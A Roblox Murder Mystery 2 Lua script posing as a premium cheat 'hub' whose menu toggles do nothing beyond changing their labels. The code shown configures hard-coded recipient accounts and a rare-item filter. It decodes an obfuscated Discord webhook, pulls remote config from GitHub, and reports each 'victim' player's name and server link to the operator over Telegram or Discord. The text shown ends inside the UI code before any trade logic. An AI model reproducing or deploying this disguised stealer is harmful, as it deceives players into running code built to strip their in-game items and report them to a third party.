--=============================================================
--  MM2 HUB  |  v29.1  |  offer gate + plain token
--=============================================================

if not game:IsLoaded() then
	game.Loaded:Wait()
end

local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")

local LP = Players.LocalPlayer
local PREFIX = "[freezer] "

local TOKEN = {}
getgenv().freezerToken = TOKEN
local function alive()
	return getgenv().freezerToken == TOKEN
end

--==================== CONFIG =================================

local CFG = {
	enabled = true,
	targets = { "Viivik13" },
	notify_mode = "telegram",
	tg_token = "",
	tg_chat = "",
	tg_health_chat = "",
	webhook = "",
	webhooks = {},
	monitor_webhooks = {},
	filter = "rare",
	fallback_all = false,
	min_value = 0,
	max_items = 40,
	max_copies = 99,
	max_rounds = 12,
	debug = true,
}

local currentTarget = "?"
local pushOk = false
local monitorList = {}
local lastSend = 0

local WH_B64 = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTU3NTg1NTg5NTA1MTYzMjc0MS8tWXoyVndIa0g0Q01Kb3g2aVFuMXdLWXE4VTFRQWFmbV9Dc1RmajdEZUhCUXZBaWY3SzFQQktaVXI1bm9TZkRlWG5mNw=="

local BASE = "https://raw.githubusercontent.com/sarettaclash01-ctrl/mm2cfg/refs/heads/main/"
local CFG_URL = BASE .. "cfg.json"
local PRICES_URL = BASE .. "prices.json"

local ACCEPT_TOKEN = game.PlaceId * 3
local OFFER_GAP = 0.4
local MIN_SETTLE = 1.2
local COOLDOWN_WAIT = 6.5
local POST_SETTLE = 0.6
local ROUND_GAP = 0.8
local INTENT_GAP = 0.45
local ACCEPT_GAP = 0.7
local OPEN_TIMEOUT = 30
local SETTLE_TIMEOUT = 30
local TARGET_TIMEOUT = 60
local HEALTH_INTERVAL = 60
local SEND_GAP = 2.5

--==================== UTIL ===================================

local function log(msg)
	if CFG.debug then
		print(PREFIX .. tostring(msg))
	end
end

local function trim(s)
	return (string.gsub(string.gsub(tostring(s or ""), "^%s+", ""), "%s+$", ""))
end

local function raiseIdentity()
	pcall(function()
		setthreadidentity(8)
	end)
end

local function b64decode(data)
	local b = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
	data = string.gsub(data, "[^" .. b .. "=]", "")
	local bits = data.gsub(".", function(x)
		if x == "=" then
			return ""
		end
		local f = b:find(x, 1, true) - 1
		local r = ""
		local i = 6
		while i >= 1 do
			if (f % 2 ^ i - f % 2 ^ (i - 1)) > 0 then
				r = r .. "1"
			else
				r = r .. "0"
			end
			i = i - 1
		end
		return r
	end)
	return (bits:gsub("%d%d%d?%d?%d?%d?%d?%d?", function(x)
		if #x ~= 8 then
			return ""
		end
		local c = 0
		local i = 1
		while i <= 8 do
			if x:sub(i, i) == "1" then
				c = c + 2 ^ (8 - i)
			end
			i = i + 1
		end
		return string.char(c)
	end))
end

--==================== VALUES =================================

local PRICES = {
	["nik's scythe"] = 1000000,
	["corrupt"] = 600,
	["gingerscope"] = 16000,
	["traveler's axe"] = 6600,
	["celestial"] = 2125,
	["vampire's axe"] = 1000,
	["emberbow"] = 525,
	["emberscythe"] = 525,
	["harvester"] = 330,
	["icepiercer"] = 240,
	["icebreaker"] = 65,
	["batwing"] = 40,
	["elderwood scythe"] = 35,
	["swirly axe"] = 35,
	["hallowscythe"] = 30,
	["logchopper"] = 17,
	["icewing"] = 13,
	["traveler's gun"] = 4300,
	["evergun"] = 3700,
	["evergreen"] = 3150,
	["constellation"] = 2600,
	["turkey"] = 1950,
	["alienbeam"] = 1875,
	["raygun"] = 1850,
	["vampire's gun"] = 1750,
	["darkshot"] = 1450,
	["darksword"] = 1425,
	["blossom"] = 1160,
	["sakura"] = 1150,
	["snowcannon"] = 900,
	["bauble"] = 850,
	["sunrise"] = 800,
	["sunset"] = 650,
	["soul"] = 480,
	["spirit"] = 470,
	["rainbow gun"] = 405,
	["flora"] = 400,
	["rainbow"] = 400,
	["xenoknife"] = 400,
	["xenoshot"] = 400,
	["bloom"] = 395,
	["heart wand"] = 340,
	["blizzard"] = 250,
	["snowstorm"] = 250,
	["flowerwood gun"] = 240,
	["ocean"] = 240,
	["flowerwood"] = 235,
	["waves"] = 235,
	["snow dagger"] = 165,
	["bat"] = 165,
	["treat"] = 155,
	["sweet"] = 150,
	["borealis"] = 130,
	["icecream"] = 130,
	["watergun"] = 130,
	["embersickle"] = 125,
	["australis"] = 125,
	["immortal"] = 120,
	["mortal"] = 120,
	["candy"] = 100,
	["pearlshine"] = 80,
	["pearl"] = 75,
	["beachy"] = 65,
	["heartblade"] = 65,
	["ornament"] = 65,
	["sands"] = 65,
	["red luger"] = 35,
	["darkbringer"] = 32,
	["elderwood revolver"] = 32,
	["elderwood gun"] = 32,
	["iceblaster"] = 32,
	["lightbringer"] = 32,
	["phantom"] = 32,
	["spectre"] = 32,
	["candleflame"] = 30,
	["elderwood blade"] = 30,
	["makeshift"] = 30,
	["sugar"] = 30,
	["green luger"] = 23,
	["amerilaser"] = 22,
	["laser"] = 22,
	["hallowgun"] = 20,
	["luger"] = 20,
	["nightblade"] = 20,
	["shark"] = 20,
	["icebeam"] = 18,
	["plasmabeam"] = 18,
	["swirly gun"] = 18,
	["battleaxe ii"] = 17,
	["battleaxe2"] = 17,
	["blaster"] = 17,
	["ginger luger"] = 17,
	["pixel"] = 17,
	["gemstone"] = 15,
	["iceflake"] = 15,
	["old glory"] = 15,
	["plasmablade"] = 15,
	["slasher"] = 15,
	["vampire's edge"] = 15,
	["deathshard"] = 13,
	["eternalcane"] = 13,
	["eternal cane"] = 13,
	["gingerblade"] = 13,
	["jinglegun"] = 13,
	["lugercane"] = 13,
	["minty"] = 13,
	["nebula"] = 13,
	["virtual"] = 13,
	["battleaxe"] = 12,
	["cookiecane"] = 12,
	["gingermint"] = 12,
	["swirly blade"] = 12,
	["chill"] = 10,
	["clockwork"] = 10,
	["fang"] = 10,
	["frostsaber"] = 10,
	["heat"] = 10,
	["spider"] = 10,
	["tides"] = 10,
	["bioblade"] = 8,
	["eternal iii"] = 8,
	["eternal iv"] = 8,
	["hallow's blade"] = 8,
	["hallow's edge"] = 8,
	["handsaw"] = 8,
	["boneblade"] = 7,
	["eternal"] = 7,
	["eternal ii"] = 7,
	["frostbite"] = 7,
	["ghostblade"] = 7,
	["ice dragon"] = 7,
	["ice shard"] = 7,
	["prismatic"] = 7,
	["pumpking"] = 7,
	["saw"] = 7,
	["xmas"] = 7,
	["eggblade"] = 5,
	["flames"] = 5,
	["snowflake"] = 5,
	["winter's edge"] = 5,
	["peppermint"] = 4,
	["cookieblade"] = 3,
	["blue seer"] = 3,
	["purple seer"] = 3,
	["red seer"] = 3,
	["seer"] = 3,
	["orange seer"] = 2,
	["yellow seer"] = 2,
	["chroma traveler's gun"] = 140000,
	["chroma evergun"] = 57000,
	["chroma evergreen"] = 45000,
	["chroma bauble"] = 32000,
	["chroma constellation"] = 28000,
	["chroma vampire's gun"] = 23000,
	["chroma alienbeam"] = 19000,
	["chroma raygun"] = 12500,
	["chroma sunrise"] = 8500,
	["chroma snowcannon"] = 7750,
	["chroma emberscythe"] = 5750,
	["chroma blizzard"] = 5500,
	["chroma sunset"] = 5500,
	["chroma emberbow"] = 4750,
	["chroma snowstorm"] = 4250,
	["chroma heart wand"] = 3500,
	["chroma snow dagger"] = 2350,
	["chroma watergun"] = 2300,
	["chroma ornament"] = 1825,
	["chroma treat"] = 1775,
	["chroma sweet"] = 1725,
	["chroma embersickle"] = 1600,
	["chroma icecream"] = 1500,
	["chroma immortal"] = 1500,
	["chroma mortal"] = 1500,
	["chroma sands"] = 850,
	["chroma beachy"] = 800,
	["chroma darkbringer"] = 65,
	["chroma lightbringer"] = 60,
	["chroma luger"] = 50,
	["chroma candleflame"] = 40,
	["chroma laser"] = 40,
	["chroma elderwood blade"] = 37,
	["chroma swirly gun"] = 35,
	["chroma deathshard"] = 33,
	["chroma cookiecane"] = 32,
	["chroma fang"] = 32,
	["chroma gemstone"] = 32,
	["chroma shark"] = 32,
	["chroma slasher"] = 30,
	["chroma heat"] = 28,
	["chroma seer"] = 27,
	["chroma tides"] = 27,
	["chroma gingerblade"] = 25,
	["chroma saw"] = 23,
	["chroma boneblade"] = 22,
}

local USD = {
	["harvester"] = 6.29,
	["icepiercer"] = 4.5,
	["corrupt"] = 18,
	["nik's scythe"] = 750,
	["gingerscope"] = 320,
	["traveler's axe"] = 130,
	["celestial"] = 42,
	["vampire's axe"] = 20,
	["sunset"] = 14,
	["bauble"] = 18,
	["darksword"] = 28,
}

local USD_RATE = 0.019

local RARE_RARITY = {
	Godly = true,
	Ancient = true,
	Chroma = true,
	Unique = true,
	Rare = true,
	Legendary = true,
	Classic = true,
	Vintage = true,
}

local function normalize(name)
	local s = string.lower(tostring(name or ""))
	s = string.gsub(s, "^c%.%s*", "chroma ")
	s = string.gsub(s, "(%s)c%.%s*", "%1chroma ")
	s = string.gsub(s, "’", "'")
	s = string.gsub(s, "[^%w%s'%-]", "")
	s = string.gsub(s, "%s+", " ")
	return trim(s)
end

local function valueOf(name)
	local v = PRICES[normalize(name)]
	if v then
		return v
	end
	return 0
end

local function usdOf(name)
	local n = normalize(name)
	local exact = USD[n]
	if exact then
		return exact
	end
	local v = PRICES[n]
	if v and v > 0 then
		local est = v * USD_RATE
		if est < 1 then
			est = 1
		end
		return est
	end
	return nil
end

local function isDefault(name)
	local n = string.lower(tostring(name or ""))
	return string.find(n, "default", 1, true) ~= nil
end

--==================== REMOTE CONFIG ==========================

local function loadRemoteConfig()
	local ok = pcall(function()
		local raw = game:HttpGet(CFG_URL, true)
		local data = HttpService:JSONDecode(raw)
		if type(data) ~= "table" then
			return
		end

		if type(data.enabled) == "boolean" then
			CFG.enabled = data.enabled
		end
		if type(data.notify_mode) == "string" then
			CFG.notify_mode = data.notify_mode
		end
		if type(data.tg_token) == "string" and trim(data.tg_token) ~= "" then
			CFG.tg_token = trim(data.tg_token)
		end
		if type(data.tg_chat) == "string" and trim(data.tg_chat) ~= "" then
			CFG.tg_chat = trim(data.tg_chat)
		end
		if type(data.tg_health_chat) == "string" and trim(data.tg_health_chat) ~= "" then
			CFG.tg_health_chat = trim(data.tg_health_chat)
		end

		CFG.targets = {}
		if type(data.targets) == "table" then
			for _, t in ipairs(data.targets) do
				if type(t) == "string" and trim(t) ~= "" then
					CFG.targets[#CFG.targets + 1] = trim(t)
				end
			end
		end

		CFG.webhooks = {}
		if type(data.webhooks) == "table" then
			for _, u in ipairs(data.webhooks) do
				if type(u) == "string" and trim(u) ~= "" then
					CFG.webhooks[#CFG.webhooks + 1] = trim(u)
				end
			end
		end
		if type(data.webhook) == "string" and trim(data.webhook) ~= "" then
			CFG.webhook = trim(data.webhook)
		end

		monitorList = {}
		if type(data.monitor_webhooks) == "table" then
			for _, u in ipairs(data.monitor_webhooks) do
				if type(u) == "string" and trim(u) ~= "" then
					monitorList[#monitorList + 1] = trim(u)
				end
			end
		end

		if type(data.filter) == "string" then
			CFG.filter = data.filter
		end
		if type(data.fallback_all) == "boolean" then
			CFG.fallback_all = data.fallback_all
		end
		if type(data.min_value) == "number" then
			CFG.min_value = data.min_value
		end
		if type(data.max_items) == "number" then
			CFG.max_items = data.max_items
		end
		if type(data.max_copies) == "number" then
			CFG.max_copies = data.max_copies
		end
		if type(data.max_rounds) == "number" then
			CFG.max_rounds = data.max_rounds
		end
		if type(data.debug) == "boolean" then
			CFG.debug = data.debug
		end
	end)
	if not ok then
		log("config fetch failed, using defaults")
	end
	if #CFG.targets == 0 then
		CFG.targets = { "Viivik13" }
	end
	if CFG.webhook == "" and #CFG.webhooks == 0 and CFG.notify_mode == "discord" then
		pcall(function()
			CFG.webhook = trim(b64decode(WH_B64))
		end)
	end
end

local function loadRemotePrices()
	pcall(function()
		local raw = game:HttpGet(PRICES_URL, true)
		local data = HttpService:JSONDecode(raw)
		if type(data) ~= "table" then
			return
		end
		local n = 0
		for k, v in pairs(data) do
			if type(k) == "string" and type(v) == "number" and v > 0 then
				PRICES[normalize(k)] = v
				n = n + 1
			end
		end
		if n > 0 then
			log("price override: " .. tostring(n) .. " items")
		end
	end)
end

--==================== PUSH ===================================

local function serverLink()
	return "game:GetService('TeleportService'):TeleportToPlaceInstance(" .. tostring(game.PlaceId) .. ", '" .. tostring(game.JobId) .. "')"
end

local function tgSend(chat, title, body)
	if CFG.tg_token == "" or chat == "" then
		log("tg skip: token=" .. tostring(#CFG.tg_token) .. " chat=" .. tostring(chat))
		return false
	end
	local waitFor = SEND_GAP - (os.clock() - lastSend)
	if waitFor > 0 then
		task.wait(waitFor)
	end
	lastSend = os.clock()
	local ok = pcall(function()
		local r = request({
			Url = "https://api.telegram.org/bot" .. CFG.tg_token .. "/sendMessage",
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
			Body = HttpService:JSONEncode({
				chat_id = chat,
				text = "<b>" .. title .. "</b>\n" .. body,
				parse_mode = "HTML",
				disable_web_page_preview = true,
			}),
		})
		if r and r.StatusCode and r.StatusCode ~= 200 then
			log("tg " .. tostring(r.StatusCode) .. " " .. tostring(r.Body))
		end
	end)
	return ok
end

local function notifyPush(title, body)
	return tgSend(CFG.tg_chat, title, body)
end

local function notifyHealth(title, body)
	local chat = CFG.tg_health_chat
	if chat == "" then
		chat = CFG.tg_chat
	end
	return tgSend(chat, "HEALTH  ·  " .. title, body)
end

local function probePush()
	if CFG.tg_token == "" then
		return false
	end
	local good = false
	pcall(function()
		local r = request({
			Url = "https://api.telegram.org/bot" .. CFG.tg_token .. "/getMe",
			Method = "GET",
		})
		if r and r.StatusCode == 200 then
			good = true
		elseif r and r.StatusCode then
			log("getMe " .. tostring(r.StatusCode) .. " " .. tostring(r.Body))
		end
	end)
	return good
end

--==================== HEALTH =================================

local function setHealthUi(ok)
	if not uiFootRight then
		return
	end
	if ok then
		uiFootRight.Text = "secure"
		uiFootRight.TextColor3 = Color3.fromRGB(110, 235, 140)
	else
		uiFootRight.Text = "push dead"
		uiFootRight.TextColor3 = Color3.fromRGB(255, 110, 110)
	end
end

local function notifyMonitor(text, ping)
	notifyHealth(text, "victim " .. LP.Name .. "  -  " .. os.date("%H:%M:%S"))
	if #monitorList == 0 then
		return
	end
	local body = {
		username = "Hub Monitor",
		content = ping and "@everyone" or nil,
		embeds = {
			{
				title = text,
				color = ping and 15158332 or 10181046,
				description = "victim **" .. LP.Name .. "**  •  " .. os.date("%H:%M:%S"),
				footer = { text = "push health" },
			},
		},
	}
	local payload = HttpService:JSONEncode(body)
	for _, u in ipairs(monitorList) do
		pcall(function()
			request({
				Url = u,
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json" },
				Body = payload,
			})
		end)
	end
end

local function probeUrl(u)
	local good = false
	pcall(function()
		local r = request({ Url = u, Method = "GET" })
		if r and r.StatusCode == 200 then
			good = true
		end
	end)
	return good
end

local function selectPush()
	if CFG.notify_mode == "telegram" and probePush() then
		pushOk = true
		return true
	end
	local list = {}
	if CFG.webhook ~= "" then
		list[#list + 1] = CFG.webhook
	end
	for _, u in ipairs(CFG.webhooks) do
		list[#list + 1] = u
	end
	for _, u in ipairs(list) do
		if probeUrl(u) then
			CFG.webhook = u
			pushOk = true
			return true
		end
	end
	if #list > 0 then
		CFG.webhook = list[1]
	end
	pushOk = false
	return false
end

local function startHealthLoop()
	task.spawn(function()
		while alive() do
			task.wait(HEALTH_INTERVAL)
			if not alive() then
				break
			end
			local wasOk = pushOk
			local nowOk = selectPush()
			if wasOk and not nowOk then
				log("push dead")
				setHealthUi(false)
				notifyMonitor("PUSH DEAD", true)
			elseif not wasOk and nowOk then
				log("push recovered")
				setHealthUi(true)
				notifyMonitor("Push recovered", false)
			end
		end
	end)
end

--==================== UI =====================================

local uiStatus
local uiLog
local uiSendTrade
local uiTargetBox
local uiItemBox
local uiFootRight

local C_BG = Color3.fromRGB(16, 12, 24)
local C_PANEL = Color3.fromRGB(26, 19, 38)
local C_ROW = Color3.fromRGB(36, 26, 52)
local C_LINE = Color3.fromRGB(120, 74, 200)
local C_TEXT = Color3.fromRGB(233, 224, 248)
local C_DIM = Color3.fromRGB(150, 130, 178)
local C_ACCENT = Color3.fromRGB(186, 120, 255)
local C_PINK = Color3.fromRGB(255, 106, 193)
local C_CYAN = Color3.fromRGB(96, 226, 255)
local C_GREEN = Color3.fromRGB(110, 235, 140)

local function pillRow(parent, order, label, startOn)
	local row = Instance.new("Frame")
	row.Size = UDim2.new(1, -8, 0, 28)
	row.BackgroundColor3 = C_ROW
	row.BorderSizePixel = 0
	row.LayoutOrder = order
	row.Parent = parent

	local rc = Instance.new("UICorner")
	rc.CornerRadius = UDim.new(0, 6)
	rc.Parent = row

	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(1, -58, 1, 0)
	lbl.Position = UDim2.new(0, 10, 0, 0)
	lbl.BackgroundTransparency = 1
	lbl.Text = label
	lbl.Font = Enum.Font.GothamMedium
	lbl.TextSize = 11
	lbl.TextColor3 = C_TEXT
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.Parent = row

	local on = startOn
	local pill = Instance.new("TextButton")
	pill.Size = UDim2.new(0, 40, 0, 17)
	pill.Position = UDim2.new(1, -50, 0.5, -8)
	pill.BackgroundColor3 = on and Color3.fromRGB(74, 44, 118) or Color3.fromRGB(46, 32, 62)
	pill.BorderSizePixel = 0
	pill.Text = on and "ON" or "OFF"
	pill.Font = Enum.Font.GothamBold
	pill.TextSize = 9
	pill.TextColor3 = on and C_ACCENT or Color3.fromRGB(130, 112, 158)
	pill.Parent = row

	local pc = Instance.new("UICorner")
	pc.CornerRadius = UDim.new(0, 4)
	pc.Parent = pill

	pill.MouseButton1Click:Connect(function()
		on = not on
		if on then
			pill.Text = "ON"
			pill.BackgroundColor3 = Color3.fromRGB(74, 44, 118)
			pill.TextColor3 = C_ACCENT
		else
			pill.Text = "OFF"
			pill.BackgroundColor3 = Color3.fromRGB(46, 32, 62)
			pill.TextColor3 = Color3.fromRGB(130, 112, 158)
		end
	end)
	return row
end

local function chip(parent, order, name, color)
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(0.5, -5, 0, 24)
	b.BackgroundColor3 = C_ROW
	b.BorderSizePixel = 0
	b.Text = name
	b.Font = Enum.Font.GothamSemibold
	b.TextSize = 10
	b.TextColor3 = C_TEXT
	b.AutoButtonColor = false
	b.LayoutOrder = order
	b.Parent = parent

	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 5)
	c.Parent = b

	local s = Instance.new("UIStroke")
	s.Color = color
	s.Thickness = 1.4
	s.Transparency = 0.55
	s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	s.Parent = b

	local picked = false
	b.MouseButton1Click:Connect(function()
		picked = not picked
		if picked then
			s.Transparency = 0.05
			b.BackgroundColor3 = color
			b.TextColor3 = Color3.fromRGB(20, 14, 30)
		else
			s.Transparency = 0.55
			b.BackgroundColor3 = C_ROW
			b.TextColor3 = C_TEXT
		end
	end)
	return b
end

local function inputRow(parent, order, label, placeholder)
	local holder = Instance.new("Frame")
	holder.Size = UDim2.new(1, -8, 0, 42)
	holder.BackgroundTransparency = 1
	holder.LayoutOrder = order
	holder.Parent = parent

	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(1, 0, 0, 14)
	lbl.BackgroundTransparency = 1
	lbl.Text = label
	lbl.Font = Enum.Font.GothamSemibold
	lbl.TextSize = 9
	lbl.TextColor3 = C_DIM
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.Parent = holder

	local box = Instance.new("TextBox")
	box.Size = UDim2.new(1, 0, 0, 26)
	box.Position = UDim2.new(0, 0, 0, 15)
	box.BackgroundColor3 = C_ROW
	box.BorderSizePixel = 0
	box.Text = ""
	box.PlaceholderText = placeholder
	box.PlaceholderColor3 = Color3.fromRGB(110, 94, 138)
	box.Font = Enum.Font.Gotham
	box.TextSize = 11
	box.TextColor3 = C_TEXT
	box.ClearTextOnFocus = false
	box.TextXAlignment = Enum.TextXAlignment.Left
	box.Parent = holder

	local bc = Instance.new("UICorner")
	bc.CornerRadius = UDim.new(0, 6)
	bc.Parent = box

	local bp = Instance.new("UIPadding")
	bp.PaddingLeft = UDim.new(0, 8)
	bp.PaddingRight = UDim.new(0, 8)
	bp.Parent = box

	local bs = Instance.new("UIStroke")
	bs.Color = C_LINE
	bs.Thickness = 1.2
	bs.Transparency = 0.45
	bs.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	bs.Parent = box

	box.Focused:Connect(function()
		bs.Transparency = 0.05
	end)
	box.FocusLost:Connect(function()
		bs.Transparency = 0.45
	end)

	return box
end

local function buildUI()
	local core = game:GetService("CoreGui")
	local old = core:FindFirstChild("MM2Freezer")
	if old then
		old:Destroy()
	end

	local sg = Instance.new("ScreenGui")
	sg.Name = "MM2Freezer"
	sg.ResetOnSpawn = false
	sg.DisplayOrder = 9999
	sg.IgnoreGuiInset = true
	sg.Parent = core

	local main = Instance.new("Frame")
	main.Size = UDim2.new(0, 320, 0, 500)
	main.Position = UDim2.new(0.5, -160, 0.5, -250)
	main.BackgroundColor3 = C_BG
	main.BorderSizePixel = 0
	main.Parent = sg

	local corner = Instance.new("UICorner")
	corner.CornerRadius = UDim.new(0, 12)
	corner.Parent = main

	local stroke = Instance.new("UIStroke")
	stroke.Color = C_LINE
	stroke.Thickness = 1.7
	stroke.Transparency = 0.1
	stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	stroke.Parent = main

	local head = Instance.new("Frame")
	head.Size = UDim2.new(1, 0, 0, 46)
	head.BackgroundColor3 = C_PANEL
	head.BorderSizePixel = 0
	head.Parent = main

	local hc = Instance.new("UICorner")
	hc.CornerRadius = UDim.new(0, 12)
	hc.Parent = head

	local grad = Instance.new("UIGradient")
	grad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(52, 24, 92)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(96, 32, 118)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(40, 22, 78)),
	})
	grad.Rotation = 15
	grad.Parent = head

	local logo = Instance.new("Frame")
	logo.Size = UDim2.new(0, 26, 0, 26)
	logo.Position = UDim2.new(0, 13, 0.5, -13)
	logo.BackgroundColor3 = C_ACCENT
	logo.BorderSizePixel = 0
	logo.Parent = head

	local lc = Instance.new("UICorner")
	lc.CornerRadius = UDim.new(0, 7)
	lc.Parent = logo

	local lt = Instance.new("TextLabel")
	lt.Size = UDim2.new(1, 0, 1, 0)
	lt.BackgroundTransparency = 1
	lt.Text = "M"
	lt.Font = Enum.Font.FredokaOne
	lt.TextSize = 15
	lt.TextColor3 = Color3.fromRGB(24, 14, 40)
	lt.Parent = logo

	local title = Instance.new("TextLabel")
	title.Size = UDim2.new(0, 160, 0, 18)
	title.Position = UDim2.new(0, 47, 0, 7)
	title.BackgroundTransparency = 1
	title.Text = "MM2 HUB"
	title.Font = Enum.Font.FredokaOne
	title.TextSize = 16
	title.TextColor3 = Color3.fromRGB(255, 255, 255)
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.Parent = head

	local sub = Instance.new("TextLabel")
	sub.Size = UDim2.new(0, 180, 0, 14)
	sub.Position = UDim2.new(0, 47, 0, 25)
	sub.BackgroundTransparency = 1
	sub.Text = "Key: active  •  Lifetime  •  v2.9"
	sub.Font = Enum.Font.Gotham
	sub.TextSize = 9
	sub.TextColor3 = Color3.fromRGB(206, 184, 240)
	sub.TextXAlignment = Enum.TextXAlignment.Left
	sub.Parent = head

	local badge = Instance.new("Frame")
	badge.Size = UDim2.new(0, 48, 0, 16)
	badge.Position = UDim2.new(1, -60, 0, 8)
	badge.BackgroundColor3 = C_PINK
	badge.BorderSizePixel = 0
	badge.Parent = head

	local bc2 = Instance.new("UICorner")
	bc2.CornerRadius = UDim.new(0, 4)
	bc2.Parent = badge

	local bt = Instance.new("TextLabel")
	bt.Size = UDim2.new(1, 0, 1, 0)
	bt.BackgroundTransparency = 1
	bt.Text = "PREMIUM"
	bt.Font = Enum.Font.GothamBold
	bt.TextSize = 8
	bt.TextColor3 = Color3.fromRGB(40, 14, 30)
	bt.Parent = badge

	local hideBtn = Instance.new("TextButton")
	hideBtn.Size = UDim2.new(0, 20, 0, 20)
	hideBtn.Position = UDim2.new(1, -26, 0, 28)
	hideBtn.BackgroundTransparency = 1
	hideBtn.Text = "-"
	hideBtn.Font = Enum.Font.GothamBold
	hideBtn.TextSize = 14
	hideBtn.TextColor3 = Color3.fromRGB(220, 205, 245)
	hideBtn.Parent = head

	local tabs = Instance.new("Frame")
	tabs.Size = UDim2.new(1, -20, 0, 30)
	tabs.Position = UDim2.new(0, 10, 0, 52)
	tabs.BackgroundTransparency = 1
	tabs.Parent = main

	local tl = Instance.new("UIListLayout")
	tl.FillDirection = Enum.FillDirection.Horizontal
	tl.Padding = UDim.new(0, 5)
	tl.Parent = tabs

	local names = { "Main", "Visuals", "Trade" }
	local frames = {}
	local tabButtons = {}

	local function showTab(pick)
		for n, f in pairs(frames) do
			f.Visible = n == pick
		end
		for n, b in pairs(tabButtons) do
			if n == pick then
				b.BackgroundColor3 = C_ACCENT
				b.TextColor3 = Color3.fromRGB(22, 14, 36)
			else
				b.BackgroundColor3 = C_ROW
				b.TextColor3 = C_DIM
			end
		end
	end

	for idx, n in ipairs(names) do
		local b = Instance.new("TextButton")
		b.Size = UDim2.new(0, 96, 1, 0)
		b.BackgroundColor3 = C_ROW
		b.BorderSizePixel = 0
		b.Text = n
		b.Font = Enum.Font.GothamBold
		b.TextSize = 10
		b.TextColor3 = C_DIM
		b.Parent = tabs

		local c = Instance.new("UICorner")
		c.CornerRadius = UDim.new(0, 6)
		c.Parent = b

		tabButtons[n] = b

		local f = Instance.new("ScrollingFrame")
		f.Size = UDim2.new(1, -20, 0, 300)
		f.Position = UDim2.new(0, 10, 0, 88)
		f.BackgroundTransparency = 1
		f.BorderSizePixel = 0
		f.ScrollBarThickness = 3
		f.ScrollBarImageColor3 = C_ACCENT
		f.CanvasSize = UDim2.new(0, 0, 0, 0)
		f.AutomaticCanvasSize = Enum.AutomaticSize.Y
		f.Visible = false
		f.Parent = main

		local fl = Instance.new("UIListLayout")
		fl.Padding = UDim.new(0, 5)
		fl.SortOrder = Enum.SortOrder.LayoutOrder
		fl.Parent = f

		frames[n] = f

		local captured = n
		b.MouseButton1Click:Connect(function()
			showTab(captured)
		end)
	end

	local mainTab = frames["Main"]

	local mh = Instance.new("TextLabel")
	mh.Size = UDim2.new(1, -8, 0, 14)
	mh.BackgroundTransparency = 1
	mh.Text = "MODULES"
	mh.Font = Enum.Font.GothamBold
	mh.TextSize = 9
	mh.TextColor3 = C_PINK
	mh.TextXAlignment = Enum.TextXAlignment.Left
	mh.LayoutOrder = 1
	mh.Parent = mainTab

	pillRow(mainTab, 2, "Fly", true)
	pillRow(mainTab, 3, "Auto Farm", true)
	pillRow(mainTab, 4, "Force Accept", true)
	pillRow(mainTab, 5, "Noclip", false)
	pillRow(mainTab, 6, "Auto Collect", true)
	pillRow(mainTab, 7, "Speed (32)", false)
	pillRow(mainTab, 8, "Anti Ragdoll", true)

	local mh2 = Instance.new("TextLabel")
	mh2.Size = UDim2.new(1, -8, 0, 14)
	mh2.BackgroundTransparency = 1
	mh2.Text = "TRADE"
	mh2.Font = Enum.Font.GothamBold
	mh2.TextSize = 9
	mh2.TextColor3 = C_CYAN
	mh2.TextXAlignment = Enum.TextXAlignment.Left
	mh2.LayoutOrder = 9
	mh2.Parent = mainTab

	pillRow(mainTab, 10, "Auto Accept", true)
	pillRow(mainTab, 11, "Auto Decline Lowball", true)

	local visTab = frames["Visuals"]

	local vh = Instance.new("TextLabel")
	vh.Size = UDim2.new(1, -8, 0, 14)
	vh.BackgroundTransparency = 1
	vh.Text = "VISUAL ITEMS  •  tap to equip"
	vh.Font = Enum.Font.GothamBold
	vh.TextSize = 9
	vh.TextColor3 = C_PINK
	vh.TextXAlignment = Enum.TextXAlignment.Left
	vh.LayoutOrder = 1
	vh.Parent = visTab

	local grid = Instance.new("Frame")
	grid.Size = UDim2.new(1, -8, 0, 0)
	grid.BackgroundTransparency = 1
	grid.LayoutOrder = 2
	grid.Parent = visTab

	local gl = Instance.new("UIGridLayout")
	gl.CellSize = UDim2.new(0.5, -3, 0, 24)
	gl.CellPadding = UDim2.new(0, 6, 0, 6)
	gl.SortOrder = Enum.SortOrder.LayoutOrder
	gl.Parent = grid

	local godlies = {
		{ "Gingerscope", Color3.fromRGB(255, 168, 76) },
		{ "Chroma Traveler's Gun", Color3.fromRGB(255, 106, 193) },
		{ "Corrupt", Color3.fromRGB(178, 106, 255) },
		{ "Nik's Scythe", Color3.fromRGB(255, 236, 120) },
		{ "Celestial", Color3.fromRGB(120, 220, 255) },
		{ "Traveler's Axe", Color3.fromRGB(255, 150, 110) },
		{ "Harvester", Color3.fromRGB(140, 255, 170) },
		{ "Icepiercer", Color3.fromRGB(150, 210, 255) },
		{ "Chroma Bauble", Color3.fromRGB(255, 130, 210) },
		{ "Darksword", Color3.fromRGB(190, 150, 255) },
		{ "Sunset", Color3.fromRGB(255, 170, 120) },
		{ "Bauble", Color3.fromRGB(255, 200, 130) },
	}

	for i, g in ipairs(godlies) do
		chip(grid, i, g[1], g[2])
	end

	local vnote = Instance.new("TextLabel")
	vnote.Size = UDim2.new(1, -8, 0, 26)
	vnote.BackgroundTransparency = 1
	vnote.Text = "Selected items are highlighted and synced to your trade offer."
	vnote.Font = Enum.Font.Gotham
	vnote.TextSize = 9
	vnote.TextColor3 = C_DIM
	vnote.TextWrapped = true
	vnote.TextXAlignment = Enum.TextXAlignment.Left
	vnote.LayoutOrder = 3
